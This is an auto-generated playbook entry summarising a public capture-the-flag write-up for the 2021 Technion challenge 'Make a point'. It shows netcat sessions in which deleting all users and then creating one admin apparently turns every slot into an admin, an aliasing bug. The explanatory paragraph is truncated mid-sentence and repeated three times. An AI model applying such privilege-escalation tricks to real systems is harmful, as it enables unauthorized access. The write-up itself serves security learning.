# Make a point

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E9909515FE28DF47`
> Repository: Dvd848/CTFs
> Original path: 2021_Technion/Make_a_point.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2021_Technion/Make_a_point.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2021 Technion
**Difficulty:** 

## Description

Due to a worldwide virus all of our users now need to work from home. So we created a brand-new remote system for them to keep their flags online. But lately we started to suspect that someone succeeded to get the Admin's flag. Can you point us to the right direction? (no brute force is needed)

## Concept

Due to a worldwide virus all of our users now need to work from home. So we created a brand-new remote system for them to keep their flags online. But lately we started to suspect that someone succeeded to get the Admin's flag. Can you point us to the right direction? (no brute force is needed)

## Objective

Reproduce the documented solution for Make a point and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

netcat, python

## Phases

### exploitation: Solution

This challenge offers us 8 user slots and allows us to create either regular users or admin users in each of the slots. For regular users, we provide the password, while admin users use a predefined password. Only admin users should be able to call a function to read the flag, how can we get it anyway? Searching the code for vulnerabilities, we can notice the following difference. The users list is initially initializes as users = [[None, None, None] for _ in range(MAX_USERS_NUM)], but the delet

```bash
┌──(user@kali)-[/media/sf_CTFs/technion/Make_a_point]
└─$ nc ctf.cs.technion.ac.il 4142

welcome!
(you are not logged in)
please select an option:
        0) get flag!
        1) add admin user
        2) add normal user
        3) login
        4) logout
        5) delete user
        6) delete all users
        7) exit

choose an option(0-7):
>> 1
choose user slot(0-7)
        0) None
        1) None
        2) None
        3) None
        4) None
        5) None
        6) None
        7) None
>> 0
admin user created in slot number 0

welcome!
(you are not logged in)
please select an option:
        0) get flag!
        1) add admin user
        2) add normal user
        3) login
        4) logout
        5) delete user
        6) delete all users
        7) exit

choose an option(0-7):
>> 3
choose user slot(0-7)
        0) Admin
        1) None
        2) None
        3) None
        4) None
        5) None
        6) None
        7) None
```

### exploitation: Solution (command 2)

This challenge offers us 8 user slots and allows us to create either regular users or admin users in each of the slots. For regular users, we provide the password, while admin users use a predefined password. Only admin users should be able to call a function to read the flag, how can we get it anyway? Searching the code for vulnerabilities, we can notice the following difference. The users list is initially initializes as users = [[None, None, None] for _ in range(MAX_USERS_NUM)], but the delet

```bash
┌──(user@kali)-[/media/sf_CTFs/technion/Make_a_point]
└─$ nc ctf.cs.technion.ac.il 4142

welcome!
(you are not logged in)
please select an option:
        0) get flag!
        1) add admin user
        2) add normal user
        3) login
        4) logout
        5) delete user
        6) delete all users
        7) exit

choose an option(0-7):
>> 6
all users deleted

welcome!
(you are not logged in)
please select an option:
        0) get flag!
        1) add admin user
        2) add normal user
        3) login
        4) logout
        5) delete user
        6) delete all users
        7) exit

choose an option(0-7):
>> 1
choose user slot(0-7)
        0) None
        1) None
        2) None
        3) None
        4) None
        5) None
        6) None
        7) None
>> 0
admin user created in slot number 0

welcome!
(you are not logged in)
please select an option:
        0) get flag!
        1) add admin user
        2) add normal user
        3) login
        4) logout
        5) delete user
        6) delete all users
        7) exit

choose an option(0-7):
>> 3
choose user slot(0-7)
        0) Admin
        1) Admin
        2) Admin
        3) Admin
        4) Admin
        5) Admin
        6) Admin
        7) Admin
```

### exploitation: Solution (command 3)

This challenge offers us 8 user slots and allows us to create either regular users or admin users in each of the slots. For regular users, we provide the password, while admin users use a predefined password. Only admin users should be able to call a function to read the flag, how can we get it anyway? Searching the code for vulnerabilities, we can notice the following difference. The users list is initially initializes as users = [[None, None, None] for _ in range(MAX_USERS_NUM)], but the delet

Documented artifact:
welcome!
(you are not logged in)
please select an option:
        0) get flag!
        1) add admin user
        2) add normal user
        3) login
        4) logout
        5) delete user
        6) delete all users
        7) exit

choose an option(0-7):
>> 6
all users deleted

## Source

- Repository: `Dvd848/CTFs`
- Path: `2021_Technion/Make_a_point.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2021_Technion/Make_a_point.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
